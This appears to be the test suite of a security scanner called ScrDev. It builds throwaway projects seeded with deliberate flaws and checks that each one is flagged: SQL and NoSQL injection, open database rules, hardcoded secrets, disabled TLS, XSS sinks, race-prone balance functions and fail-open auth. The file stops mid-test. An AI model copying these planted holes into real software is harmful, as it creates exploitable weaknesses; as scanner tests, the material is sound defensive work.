import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
import {
  buildDeepAuditPromptPlan,
  clampBatchSize,
  detectProjectStack,
  formatAutoFixPrompt,
  formatMarkdownReport,
  formatSarifReport,
  formatTerminalReport,
  generateCycloneDxSbom,
  parseTokenBudget,
  runSecurityAudit,
  sanitizeInputPath,
  verifyLiveTarget,
  writeDeepAuditPromptFiles,
} from '../dist/index.js';
import http from 'node:http';

function createTempProject(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'scrdev-test-'));
  for (const [relPath, content] of Object.entries(files)) {
    const full = path.join(dir, relPath);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf-8');
  }
  return dir;
}

function cleanup(dir) {
  fs.rmSync(dir, { recursive: true, force: true });
}

test('Clean generic Node project passes with zero false positives', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ name: 'clean-app', scripts: { build: 'echo ok' } }),
    'src/app.js': 'export function greet(name) { return `Hello ${name}`; }\n',
  });
  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.tool, 'ScrDev');
    assert.equal(report.overallStatus, 'passed');
    assert.equal(report.overallScore, 100);
    assert.equal(report.canDeploy, true);
    assert.equal(report.summary.criticals, 0);
    assert.equal(report.summary.warnings, 0);
  } finally {
    cleanup(dir);
  }
});

test('Supabase scanner catches missing RLS, dangerous USING(true) policy, and unrevoked privileged RPC', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { '@supabase/supabase-js': '^2.0.0' } }),
    'supabase/migrations/001_init.sql': `
      CREATE TABLE public.orders (id uuid primary key, user_id uuid, total int);
      CREATE TABLE public.profiles (id uuid primary key, bio text);
      ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;
      CREATE POLICY "open_all" ON public.profiles FOR ALL TO public USING (true) WITH CHECK (true);
      CREATE FUNCTION public.credit_wallet(uid uuid, amt int) RETURNS void LANGUAGE plpgsql SECURITY DEFINER AS $$
      BEGIN UPDATE public.orders SET total = amt; END;
      $$;
    `,
  });
  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.databases.includes('supabase'));
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.includes('rls-missing-orders')));
    assert.ok(ids.some((id) => id.includes('rls-dangerous-policy-profiles')));
    assert.ok(ids.some((id) => id.includes('db-rpc-unrevoked-privileged')));
  } finally {
    cleanup(dir);
  }
});

test('MongoDB scanner catches $where, direct req.body query, tls=false, strictQuery=false, and URI leak', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { mongoose: '^8.0.0', express: '^4.19.0' } }),
    'server/users.js': `
      import mongoose from 'mongoose';
      mongoose.set('strictQuery', false);
      const uri = 'mongodb+srv://admin:SuperSecretPass99@cluster0.mongodb.net/prod?tls=false';
      export async function login(req, res) {
        const u1 = await User.findOne(req.body);
        const u2 = await User.find({ $where: 'this.age > 18' });
        return res.json({ u1, u2 });
      }
    `,
  });
  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.databases.includes('mongodb'));
    assert.ok(stack.orms.includes('mongoose'));
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('mongo-nosql-where')));
    assert.ok(ids.some((id) => id.startsWith('mongo-direct-req-input')));
    assert.ok(ids.some((id) => id.startsWith('mongo-tls-disabled')));
    assert.ok(ids.some((id) => id.startsWith('mongo-mongoose-strict-false')));
    assert.ok(ids.some((id) => id.includes('secret-mongodb-uri')));
  } finally {
    cleanup(dir);
  }
});

test('Cloudflare scanner catches Wrangler [vars] secrets, D1 SQL injection, and unvalidated R2 key', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { hono: '^4.0.0' }, devDependencies: { wrangler: '^3.0.0' } }),
    'wrangler.toml': `
      name = "my-worker"
      [[d1_databases]]
      binding = "DB"
      database_name = "prod"
      [[r2_buckets]]
      binding = "BUCKET"
      bucket_name = "uploads"
      [vars]
      PUBLIC_APP_NAME = "demo"
      JWT_SECRET = "my-super-real-secret-value-123"
    `,
    'src/index.ts': `
      export default {
        async fetch(req: Request, env: any) {
          const url = new URL(req.url);
          const id = url.searchParams.get('id');
          await env.DB.prepare(\`SELECT * FROM users WHERE id = '\${id}'\`).first();
          const obj = await env.BUCKET.get(url.pathname);
          return new Response(obj?.body);
        }
      };
    `,
  });
  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.clouds.includes('cloudflare'));
    assert.ok(stack.databases.includes('cloudflare-d1'));
    assert.ok(stack.databases.includes('cloudflare-r2'));
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.includes('cf-wrangler-secret-var-JWT_SECRET')));
    assert.ok(ids.some((id) => id.startsWith('cf-d1-sqli')));
    assert.ok(ids.some((id) => id.startsWith('cf-r2-key-unvalidated')));
  } finally {
    cleanup(dir);
  }
});

test('Firebase scanner catches open Firestore rules, test-mode rule, open RTDB rules, and Admin SA JSON', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { firebase: '^11.0.0' } }),
    'firestore.rules': `
      rules_version = '2';
      service cloud.firestore {
        match /databases/{database}/documents {
          match /orders/{orderId} {
            allow read, write: if true;
          }
          match /temp/{doc} {
            allow read, write: if request.time < timestamp.date(2024, 1, 1);
          }
        }
      }
    `,
    'database.rules.json': JSON.stringify({ rules: { '.read': true, '.write': true } }),
    'firebase-admin-key.json': JSON.stringify({
      type: 'service_account',
      client_email: 'firebase-adminsdk@demo.iam.gserviceaccount.com',
      private_key: '-----BEGIN PRIVATE KEY-----\nMIIEvAIBADANBg==\n-----END PRIVATE KEY-----\n',
    }),
  });
  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.clouds.includes('firebase'));
    assert.ok(stack.databases.includes('firebase-firestore'));
    assert.ok(stack.databases.includes('firebase-rtdb'));
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('firebase-open-rule')));
    assert.ok(ids.some((id) => id.startsWith('firebase-test-mode-rule')));
    assert.ok(ids.some((id) => id.startsWith('firebase-rtdb-open')));
    assert.ok(ids.some((id) => id.startsWith('firebase-service-account-json')));
  } finally {
    cleanup(dir);
  }
});

test('SQL/ORM scanner catches Prisma unsafe raw, hardcoded schema URL, Drizzle sql.raw, TypeORM synchronize, sslmode=disable', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({
      dependencies: { '@prisma/client': '^6.0.0', 'drizzle-orm': '^0.38.0', typeorm: '^0.3.20' },
    }),
    'prisma/schema.prisma': `
      datasource db {
        provider = "postgresql"
        url = "postgresql://root:secret123@db.prod.internal:5432/app?sslmode=disable"
      }
    `,
    'server/db.ts': `
      export async function badQueries(prisma: any, db: any, id: string) {
        const ds = { synchronize: true, ssl: { rejectUnauthorized: false } };
        await prisma.$queryRawUnsafe(\`SELECT * FROM users WHERE id = \${id}\`);
        await db.execute(sql.raw(\`DELETE FROM logs WHERE id = \${id}\`));
        return ds;
      }
    `,
  });
  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.orms.includes('prisma'));
    assert.ok(stack.orms.includes('drizzle'));
    assert.ok(stack.orms.includes('typeorm'));
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('prisma-hardcoded-db-url')));
    assert.ok(ids.some((id) => id.startsWith('prisma-raw-unsafe-sqli')));
    assert.ok(ids.some((id) => id.startsWith('drizzle-sql-raw-sqli')));
    assert.ok(ids.some((id) => id.startsWith('typeorm-synchronize-true')));
    assert.ok(ids.some((id) => id.startsWith('sql-ssl-disabled')));
  } finally {
    cleanup(dir);
  }
});

test('Redis, AWS, and Docker scanners detect plaintext Redis, S3 public ACL, DynamoDB injection, and Docker risks', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({
      dependencies: {
        ioredis: '^5.0.0',
        '@aws-sdk/client-s3': '^3.0.0',
        '@aws-sdk/client-dynamodb': '^3.0.0',
      },
    }),
    '.env.production': 'REDIS_URL=redis://redis.prod.example.com:6379\n',
    'server/cloud.ts': `
      export async function risky(redis: any, s3: any, ddb: any, userId: string) {
        await redis.flushall();
        await redis.eval(\`return redis.call('GET', '\${userId}')\`, 0);
        await s3.putObject({ Bucket: 'b', Key: 'k', ACL: 'public-read-write' });
        await ddb.scan({ TableName: 'T', FilterExpression: \`userId = \${userId}\` });
      }
    `,
    'docker-compose.yml': `
services:
  db:
    image: postgres:16
    ports:
      - "5432:5432"
    environment:
      POSTGRES_PASSWORD: postgres
      POSTGRES_HOST_AUTH_METHOD: trust
`,
    Dockerfile: `
FROM node:22-alpine
ENV API_SECRET=super_hardcoded_secret_value
CMD ["node", "index.js"]
`,
  });
  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.databases.includes('redis'));
    assert.ok(stack.databases.includes('dynamodb'));
    assert.ok(stack.databases.includes('s3'));
    assert.equal(stack.hasDocker, true);

    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('redis-plaintext-uri')));
    assert.ok(ids.some((id) => id.startsWith('redis-dangerous-flush')));
    assert.ok(ids.some((id) => id.startsWith('redis-lua-injection')));
    assert.ok(ids.some((id) => id.startsWith('aws-s3-public-acl')));
    assert.ok(ids.some((id) => id.startsWith('aws-dynamodb-expr-injection')));
    assert.ok(ids.some((id) => id.startsWith('docker-db-port-exposed')));
    assert.ok(ids.some((id) => id.startsWith('docker-pg-trust-auth')));
    assert.ok(ids.some((id) => id.startsWith('docker-weak-db-password')));
    assert.ok(ids.some((id) => id.startsWith('docker-dockerfile-secret')));
    assert.ok(ids.includes('docker-runs-as-root'));
  } finally {
    cleanup(dir);
  }
});

test('Universal Secrets & Web/Auth SAST catches NEXT_PUBLIC_ secret, JWT secret, CORS wildcard+creds, TLS off, XSS', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { next: '^15.0.0', express: '^4.19.0' } }),
    '.env': 'NEXT_PUBLIC_DATABASE_URL=postgres://u:p@db.host/app\n',
    'server/auth.ts': `
      process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';
      const token = jwt.sign({ role: 'admin' }, 'hardcoded-secret-key');
      const corsCfg = { origin: '*', credentials: true };
      export const x = { token, corsCfg };
    `,
    'app/page.tsx': `
      export default function Page({ html }: { html: string }) {
        return <div dangerouslySetInnerHTML={{ __html: html }} />;
      }
    `,
  });
  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.includes('env-public-secret-expose')));
    assert.ok(ids.some((id) => id.startsWith('web-tls-verification-disabled')));
    assert.ok(ids.some((id) => id.startsWith('auth-jwt-hardcoded-secret')));
    assert.ok(ids.some((id) => id.startsWith('web-cors-wildcard-credentials')));
    assert.ok(ids.some((id) => id.startsWith('web-xss-unsanitized-html')));

    const md = formatMarkdownReport(report);
    const term = formatTerminalReport(report);
    const prompt = formatAutoFixPrompt(report);
    assert.ok(md.includes('ScrDev'));
    assert.ok(term.includes('ScrDev'));
    assert.ok(prompt.includes('ScrDev AUTO-FIX'));
  } finally {
    cleanup(dir);
  }
});

test('CLI detect/scan and MCP stdio server respond properly', () => {
  const rootDir = path.resolve(__dirname, '..');
  const cliPath = path.join(rootDir, 'bin', 'scrdev.js');

  const ver = spawnSync(process.execPath, [cliPath, '--version'], { encoding: 'utf-8' });
  assert.equal(ver.status, 0);
  assert.equal(ver.stdout.trim(), '3.0.1');

  const detect = spawnSync(process.execPath, [cliPath, 'detect', rootDir, '--json'], { encoding: 'utf-8' });
  assert.equal(detect.status, 0);
  const stack = JSON.parse(detect.stdout);
  assert.ok(stack.languages.includes('TypeScript'));

  const mcpInput = [
    JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} }),
    JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/list', params: {} }),
    JSON.stringify({
      jsonrpc: '2.0',
      id: 3,
      method: 'tools/call',
      params: { name: 'scrdev_detect_stack', arguments: { projectPath: rootDir } },
    }),
  ].join('\n') + '\n';

  const mcpRes = spawnSync(process.execPath, [cliPath, 'mcp'], {
    input: mcpInput,
    encoding: 'utf-8',
  });
  assert.equal(mcpRes.status, 0);
  const lines = mcpRes.stdout.trim().split(/\r?\n/).map((l) => JSON.parse(l));
  assert.equal(lines.length, 3);
  assert.equal(lines[0].result.serverInfo.name, 'scrdev');
  const toolNames = lines[1].result.tools.map((t) => t.name);
  assert.deepEqual(toolNames, ['scrdev_scan', 'scrdev_autofix_prompt', 'scrdev_detect_stack']);
  assert.ok(lines[2].result.content[0].text.includes('TypeScript'));
});

test('Auto-unwraps nested ZIP wrapper folder, ignores re-added SQL column & static style CSS', async () => {
  const dir = createTempProject({
    'repo-main/package.json': JSON.stringify({
      dependencies: { '@supabase/supabase-js': '^2.0.0', react: '^19.0.0' },
      scripts: { build: 'echo ok' },
    }),
    'repo-main/supabase/migrations/001_reset.sql': `
      CREATE TABLE public.banners (id uuid primary key, position_x numeric);
      ALTER TABLE public.banners ENABLE ROW LEVEL SECURITY;
      ALTER TABLE public.banners DROP COLUMN IF EXISTS position_x;
      ALTER TABLE public.banners ADD COLUMN position_x numeric DEFAULT 50;
    `,
    'repo-main/src/Banner.tsx': `
      export function Banner({ supabase }: any) {
        supabase.from('banners').update({ position_x: 10 });
        return (
          <>
            <style dangerouslySetInnerHTML={{ __html: \`@keyframes shake { 0% { opacity: 1; } }\` }} />
            <script dangerouslySetInnerHTML={{ __html: \`console.log("ok")\` }} />
          </>
        );
      }
    `,
  });
  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.projectPath, path.join(dir, 'repo-main'));
    assert.equal(report.overallStatus, 'passed', JSON.stringify(report.pillars, null, 2));
    assert.equal(report.overallScore, 100);
  } finally {
    cleanup(dir);
  }
});

test('Deep-Audit Planner splits hotspots by batchSize (/5../50), tokenBudget (100k/200k), writes .md parts & Dual-Role playbook', async () => {
  assert.equal(clampBatchSize(2), 5);
  assert.equal(clampBatchSize(15), 15);
  assert.equal(clampBatchSize(99), 50);
  assert.equal(parseTokenBudget('100k'), 100_000);
  assert.equal(parseTokenBudget('200k'), 200_000);

  const files = {
    'package.json': JSON.stringify({ dependencies: { express: '^4.19.0', mongoose: '^8.0.0' } }),
    'server/auth/login.ts': 'export const login = () => {};\n',
    'server/auth/session.ts': 'export const session = () => {};\n',
    'server/auth/middleware.ts': 'export const guard = () => {};\n',
    'server/payment/checkout.ts': 'export const checkout = () => {};\n',
    'server/payment/wallet.ts': 'export const withdraw = () => {};\n',
    'server/payment/voucher.ts': 'export const redeem = () => {};\n',
    'server/payment/webhook.ts': 'export const webhook = () => {};\n',
    'server/api/orders.ts': 'export const orders = () => {};\n',
    'server/api/users.ts': 'export const users = () => {};\n',
    'server/api/upload.ts': 'export const upload = () => {};\n',
    'server/admin/dashboard.ts': 'export const admin = () => {};\n',
    'server/admin/payouts.ts': 'export const payouts = () => {};\n',
  };
  const dir = createTempProject(files);
  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });

    // Split by batchSize = 5 -> 12 hotspots -> 3 parts (5, 5, 2)
    const plan = buildDeepAuditPromptPlan(report, { batchSize: 5, tokenBudget: 100_000 });
    assert.equal(plan.totalHotspots, 12);
    assert.equal(plan.parts.length, 3);
    assert.ok(plan.parts.every((p) => p.files.length <= 5));
    assert.ok(plan.parts[0].promptText.includes('Protokol Pengambilan Keputusan Auditor Senior'));
    assert.ok(plan.parts[0].promptText.includes('Cross-Layer Trace'));
    assert.ok(plan.parts[0].promptText.includes('Batasan Scanner Statis & Mode Akses Penuh CLI'));
    assert.ok(plan.parts[0].promptText.includes('part-2.md'));
    assert.ok(plan.parts[1].promptText.includes('Protokol Auditor Senior (Wajib)'));
    assert.ok(plan.parts[2].promptText.includes('Pengujian 2 Sisi Real-Time'));
    assert.ok(plan.parts[2].promptText.includes('Checkout & Price/Qty Tampering'));
    assert.ok(plan.parts[2].promptText.includes('Race Condition / Double-Spend'));

    // Verify writing INDEX.md + part-1..3.md
    const outDir = path.join(dir, 'scrdev-prompts');
    const written = writeDeepAuditPromptFiles(plan, outDir);
    assert.ok(fs.existsSync(written.indexPath));
    assert.equal(written.partPaths.length, 3);
    for (const p of written.partPaths) {
      assert.ok(fs.existsSync(p));
    }

    // Verify token-budget split even when batchSize = 50: 2 big files (~150KB each = ~40k tokens each > 60.5k safe budget for 100k)
    fs.writeFileSync(path.join(dir, 'server/api/huge1.ts'), '// ' + 'x'.repeat(150_000));
    fs.writeFileSync(path.join(dir, 'server/api/huge2.ts'), '// ' + 'y'.repeat(150_000));
    const plan100k = buildDeepAuditPromptPlan(report, { batchSize: 50, tokenBudget: 100_000 });
    const plan200k = buildDeepAuditPromptPlan(report, { batchSize: 50, tokenBudget: 200_000 });
    assert.ok(plan100k.parts.length >= 2, '100k budget should split two ~40k-token files');
    assert.ok(plan200k.parts.length < plan100k.parts.length, '200k budget should require fewer parts than 100k');
  } finally {
    cleanup(dir);
  }
});

test('Interactive menu sanitizes pasted paths and executes guided flows', () => {
  const rootDir = path.resolve(__dirname, '..');
  const cliPath = path.join(rootDir, 'bin', 'scrdev.js');

  assert.equal(sanitizeInputPath(`"${rootDir}"`), rootDir);
  assert.equal(sanitizeInputPath(`& '${rootDir}'`), rootDir);
  assert.equal(sanitizeInputPath('   ', rootDir), rootDir);

  // Choose [4] Deteksi Stack -> paste quoted path -> [0] Exit
  const res = spawnSync(process.execPath, [cliPath, 'menu'], {
    input: `4\n"${rootDir}"\n0\n`,
    encoding: 'utf-8',
  });
  assert.equal(res.status, 0);
  assert.ok(res.stdout.includes('Pilih mode audit yang ingin dijalankan'));
  assert.ok(res.stdout.includes('Di mana letak folder project Anda?'));
  assert.ok(res.stdout.includes('Stack Detection'));
  assert.ok(res.stdout.includes('TypeScript'));
});

test('v2.3.0 rules detect raw_user_meta_data auth bypass, balance race RPC, JSON-LD XSS, and Math.random secret (and clear when fixed)', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { '@supabase/supabase-js': '^2.0.0', react: '^19.0.0' } }),
    'supabase/migrations/001_vuln.sql': `
      CREATE TABLE public.profiles (id uuid primary key, kuas_balance int default 0);
      ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;

      CREATE OR REPLACE FUNCTION public.handle_new_user() RETURNS trigger LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
      BEGIN
        IF (NEW.raw_user_meta_data->>'email_verified_via_otp')::boolean = true THEN
          INSERT INTO public.profiles(id) VALUES (NEW.id);
        END IF;
        RETURN NEW;
      END;
      $$;

      CREATE OR REPLACE FUNCTION public.spend_kuas(p_user uuid, p_amt int) RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
      DECLARE v_bal int;
      BEGIN
        SELECT kuas_balance INTO v_bal FROM public.profiles WHERE id = p_user;
        IF v_bal < p_amt THEN RAISE EXCEPTION 'insufficient'; END IF;
        UPDATE public.profiles SET kuas_balance = kuas_balance - p_amt WHERE id = p_user;
      END;
      $$;
    `,
    'src/seo.tsx': `
      export function Seo({ schema }: { schema: any }) {
        return <script type="application/ld+json">{JSON.stringify(schema)}</script>;
      }
      export function makeTemp() {
        const password = Math.random().toString(36).slice(-8);
        return password;
      }
    `,
  });

  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('db-auth-raw-user-meta-bypass-')), `missing auth-meta finding in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('db-rpc-balance-race-')), `missing balance-race finding in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('web-xss-jsonld-breakout-')), `missing json-ld finding in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('crypto-weak-math-random-')), `missing weak-rand finding in ${ids.join(', ')}`);

    // Now apply a hardening migration + safe TSX and confirm all 4 findings clear cleanly
    fs.writeFileSync(
      path.join(dir, 'supabase/migrations/002_fix.sql'),
      `
        CREATE OR REPLACE FUNCTION public.handle_new_user() RETURNS trigger LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
        BEGIN
          IF NEW.email_confirmed_at IS NOT NULL THEN
            INSERT INTO public.profiles(id) VALUES (NEW.id);
          END IF;
          RETURN NEW;
        END;
        $$;

        CREATE OR REPLACE FUNCTION public.spend_kuas(p_user uuid, p_amt int) RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
        DECLARE v_bal int;
        BEGIN
          SELECT kuas_balance INTO v_bal FROM public.profiles WHERE id = p_user FOR UPDATE;
          IF v_bal < p_amt THEN RAISE EXCEPTION 'insufficient'; END IF;
          UPDATE public.profiles SET kuas_balance = kuas_balance - p_amt WHERE id = p_user AND kuas_balance >= p_amt;
        END;
        $$;
      `,
      'utf-8'
    );
    fs.writeFileSync(
      path.join(dir, 'src/seo.tsx'),
      `
        export function Seo({ schema }: { schema: any }) {
          const safe = JSON.stringify(schema).replace(/</g, '\\\\u003c');
          return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: safe }} />;
        }
      `,
      'utf-8'
    );

    const fixedReport = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    const fixedIds = fixedReport.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(!fixedIds.some((id) => id.startsWith('db-auth-raw-user-meta-bypass-')));
    assert.ok(!fixedIds.some((id) => id.startsWith('db-rpc-balance-race-')));
    assert.ok(!fixedIds.some((id) => id.startsWith('web-xss-jsonld-breakout-')));
    assert.ok(!fixedIds.some((id) => id.startsWith('crypto-weak-math-random-')));
  } finally {
    cleanup(dir);
  }
});

test('v2.4.0 rules detect negative-price minting, BOLA RPC, orphaned overloads, fail-open auth, JWT override, URL pollution & backslash redirect', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { '@supabase/supabase-js': '^2.90.0', react: '^19.0.0' } }),
    'supabase/migrations/001_v24_vuln.sql': `
      CREATE TABLE public.profiles (user_id uuid primary key, kuas_balance int default 0);
      ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;

      CREATE OR REPLACE FUNCTION public.purchase_item_v24(p_item text, p_price numeric)
      RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
      BEGIN
        UPDATE public.profiles SET kuas_balance = kuas_balance - p_price WHERE user_id = auth.uid() AND kuas_balance >= p_price;
      END;
      $$;

      CREATE OR REPLACE FUNCTION public.process_vip_v24(p_user_id uuid, p_artist uuid)
      RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
      BEGIN
        UPDATE public.profiles SET kuas_balance = kuas_balance - 50 WHERE user_id = p_user_id AND kuas_balance >= 50;
      END;
      $$;

      CREATE OR REPLACE FUNCTION public.purchase_item_v24(p_item text, p_price numeric, p_extra text)
      RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
      BEGIN
        IF p_price IS NULL OR p_price <= 0 THEN RAISE EXCEPTION 'invalid'; END IF;
        UPDATE public.profiles SET kuas_balance = kuas_balance - p_price WHERE user_id = auth.uid() AND kuas_balance >= p_price;
      END;
      $$;
    `,
    'supabase/functions/pay/index.ts': `
      export function checkKey(expected: string) {
        if (!expected) return { ok: true };
        return { ok: false };
      }
      export async function handler(req: Request, supabaseUrl: string, supabaseServiceKey: string, orderId: string) {
        const authHeader = req.headers.get('Authorization')!;
        const sb = createClient(supabaseUrl, supabaseServiceKey, { global: { headers: { Authorization: authHeader } } });
        await fetch(\`https://api.paypal.com/v2/checkout/orders/\${orderId}\`);
        return sb;
      }
    `,
    'src/redirect.ts': `
      export function saveReturn(returnUrl: string | null) {
        if (returnUrl?.startsWith("/") && !returnUrl.startsWith("//")) {
          return returnUrl;
        }
        return "/";
      }
    `,
  });

  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('db-rpc-bola-unverified-user-param-')), `missing bola in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('db-rpc-orphaned-overload-')), `missing overload in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('auth-fail-open-secret-')), `missing fail-open in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('supabase-service-client-jwt-override-')), `missing jwt-override in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('web-ssrf-unencoded-url-param-')), `missing url-param in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('web-open-redirect-backslash-')), `missing backslash-redirect in ${ids.join(', ')}`);

    // Dedicated negative-price minting check (single signature without > 0 guard)
    const mintDir = createTempProject({
      'package.json': JSON.stringify({ dependencies: { '@supabase/supabase-js': '^2.90.0' } }),
      'supabase/migrations/001_mint.sql': `
        CREATE TABLE public.profiles (user_id uuid primary key, kuas_balance int default 0);
        ALTER TABLE public.profiles ENABLE ROW LEVEL SECURITY;
        CREATE OR REPLACE FUNCTION public.buy_item(p_item text, p_price numeric)
        RETURNS void LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
        BEGIN
          UPDATE public.profiles SET kuas_balance = kuas_balance - p_price WHERE user_id = auth.uid() AND kuas_balance >= p_price;
        END;
        $$;
      `,
    });
    try {
      const mintReport = await runSecurityAudit(mintDir, { skipDeps: true, skipGitFetch: true });
      const mintIds = mintReport.pillars.flatMap((p) => p.findings).map((f) => f.id);
      assert.ok(mintIds.some((id) => id.startsWith('db-rpc-negative-price-mint-')), `missing negative-price-mint in ${mintIds.join(', ')}`);
    } finally {
      cleanup(mintDir);
    }
  } finally {
    cleanup(dir);
  }
});

test('v2.4.0 Stack Freshness detects deprecated SDKs, EOL frameworks/Docker, legacy Deno Edge imports, and prereleases', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({
      engines: { node: '>=18.0.0' },
      dependencies: {
        '@google/generative-ai': '^0.24.1',
        'aws-sdk': '^2.1600.0',
        react: '^17.0.2',
        vite: '^4.5.0',
        nitro: '3.0.260603-beta',
      },
    }),
    'supabase/functions/demo/index.ts': `
      import "https://deno.land/x/xhr@0.1.0/mod.ts";
      import { serve } from "https://deno.land/std@0.168.0/http/server.ts";
      import { createClient } from "https://esm.sh/@supabase/supabase-js@2.38.4";
      serve(() => new Response(String(typeof createClient)));
    `,
    Dockerfile: `
FROM node:18-alpine
USER node
CMD ["node", "index.js"]
`,
  });

  try {
    const stack = detectProjectStack(dir);
    assert.ok(stack.freshness);
    assert.equal(stack.freshness.status, 'outdated');
    const fIds = stack.freshness.items.map((i) => i.id);
    assert.ok(fIds.includes('freshness-deprecated--google-generative-ai'));
    assert.ok(fIds.includes('freshness-deprecated-aws-sdk'));
    assert.ok(fIds.includes('freshness-eol-react'));
    assert.ok(fIds.includes('freshness-eol-vite'));
    assert.ok(fIds.includes('freshness-eol-node-engine'));
    assert.ok(fIds.includes('freshness-prerelease-nitro'));
    assert.ok(fIds.includes('freshness-deno-std-legacy'));
    assert.ok(fIds.includes('freshness-deno-supabase-js-outdated'));
    assert.ok(fIds.includes('freshness-deno-xhr-polyfill'));
    assert.ok(fIds.some((id) => id.startsWith('freshness-docker-eol-docker-node-js-18')));

    // Verify full scan surfaces freshness findings under vulnerable-dependencies pillar
    const report = await runSecurityAudit(dir, { pillars: ['vulnerable-dependencies'], skipGitFetch: true });
    const depIds = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(depIds.includes('freshness-deprecated--google-generative-ai'));
    assert.ok(depIds.includes('freshness-deno-std-legacy'));
  } finally {
    cleanup(dir);
  }
});

test('v2.5.0 rules detect Cloudflare R2 unfiltered proxy & missing nosniff/CSP, system_settings public read, moderator->admin escalation, SQL hardcoded Bearer JWT, multi-role .single(), and SSR stored-URL SSRF (and clear when hardened)', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({
      dependencies: { '@supabase/supabase-js': '^2.90.0', hono: '^4.7.0' },
      devDependencies: { wrangler: '^4.0.0' },
    }),
    'wrangler.toml': `
      name = "cdn-worker"
      [[r2_buckets]]
      binding = "R2_BUCKET"
      bucket_name = "assets"
    `,
